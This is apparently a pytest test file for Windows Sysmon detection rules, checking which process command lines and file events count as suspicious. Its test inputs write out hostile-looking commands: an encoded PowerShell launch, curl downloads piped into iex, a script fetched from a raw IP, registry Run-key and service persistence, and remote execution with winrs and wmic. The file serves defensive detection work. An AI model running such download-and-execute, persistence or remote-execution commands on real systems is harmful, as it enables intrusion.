from __future__ import annotations

import sys
from datetime import datetime
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from core import rules_win
from core.rules_win import SysmonEvent


def _event(**fields: Any) -> SysmonEvent:
    return rules_win.normalize_sysmon_event(
        fields, event_id=1, time_created=datetime(2026, 12, 20, 12, 0, 0))


def test_r2_powershell_e_alias_hits():
    assert rules_win.match_r2(_event(
        Image=r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
        CommandLine='powershell -NoProfile -e SQBFAFgA')) is True


def test_r2_hidden_inside_command_payload_is_not_top_level():
    assert rules_win.match_r2(_event(
        Image=r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
        CommandLine='powershell -NoProfile -Command "Start-Process notepad -WindowStyle Hidden"'
    )) is False


def test_r2_hidden_top_level_still_hits():
    event = _event(
        Image=r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
        CommandLine='powershell -WindowStyle Hidden -File C:\\Ops\\x.ps1')
    assert rules_win.match_r2(event) is True
    assert rules_win.test_r2_signature(event, strong_only=True) is False


def test_r3_benign_curl_queries_do_not_hit():
    api = ('curl.exe -s -H "Authorization: Bearer token" '
           'https://api.github.com/repos/example/project/actions')
    assert rules_win.match_r3(_event(CommandLine=api)) is False
    assert rules_win.match_r3(_event(
        CommandLine='curl.exe -s -o NUL https://api.github.com/')) is False
    assert rules_win.match_r3(_event(
        CommandLine='curl.exe -s -I https://github.com/')) is False


def test_r3_download_and_pipe_contexts_hit():
    assert rules_win.match_r3(_event(
        CommandLine='curl.exe -s -o C:\\Users\\Public\\a.ps1 https://example.test/a.ps1'
    )) is True
    assert rules_win.match_r3(_event(
        CommandLine='curl.exe -s https://example.test/a.ps1 | iex')) is True
    assert rules_win.match_r3(_event(
        CommandLine='powershell -c Invoke-RestMethod http://1.2.3.4/a.ps1 '
                    '-OutFile C:\\Users\\Public\\a.ps1')) is True


def test_r4_quoted_reg_and_sc_executables_hit():
    assert rules_win.match_r4(_event(
        CommandLine='"C:\\Windows\\System32\\reg.exe" add '
                    'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v X /d Y /f'
    )) is True
    assert rules_win.match_r4(_event(
        CommandLine='"C:\\Windows\\System32\\sc.exe" create Updater binPath= C:\\ProgramData\\u.exe'
    )) is True
    assert rules_win.match_r4(_event(
        CommandLine='reg add HKLM\\SOFTWARE\\Vendor /v Name /d C:\\ProgramData\\u.exe'
    )) is False


def test_r5_flags_drive_root_temp_exe_but_not_build_artifacts():
    assert rules_win.match_r5(_event(TargetFilename=r'D:\Temp\a.exe')) is True
    assert rules_win.match_r5(_event(TargetFilename=r'C:\Temp\a.exe')) is True
    assert rules_win.match_r5(_event(TargetFilename=r'D:\Temp\a.dll')) is False
    assert rules_win.match_r5(_event(TargetFilename=r'D:\Temp\a.ps1')) is False
    assert rules_win.match_r5(_event(
        TargetFilename=r'C:\Users\u\AppData\Local\Temp\a.exe')) is False


def test_r13_quoted_winrs_and_wmic_executables_hit():
    assert rules_win.match_r13(_event(
        CommandLine='"C:\\Windows\\System32\\winrs.exe" -r:127.0.0.1 cmd /c whoami'
    )) is True
    assert rules_win.match_r13(_event(
        CommandLine='"C:\\Windows\\System32\\wbem\\wmic.exe" /node:10.0.0.9 process call create cmd.exe'
    )) is True


def test_r19_replaced_noise_is_suppressed_but_other_tamper_is_not():
    assert rules_win.match_r19(_event(
        Image=r'C:\Windows\System32\curl.exe', Type='Image is replaced')) is False
    assert rules_win.match_r19(_event(
        Image=r'C:\Users\u\AppData\Local\Doubao\User Data\sandbox_runtime\pwsh\pwsh.exe',
        Type='Image is replaced')) is False
    assert rules_win.match_r19(_event(
        Image=r'C:\Users\Public\a.exe', Type='Image is replaced')) is True
    assert rules_win.match_r19(_event(
        Image=r'C:\Windows\System32\lsass.exe', Type='Image is locked for access')) is True
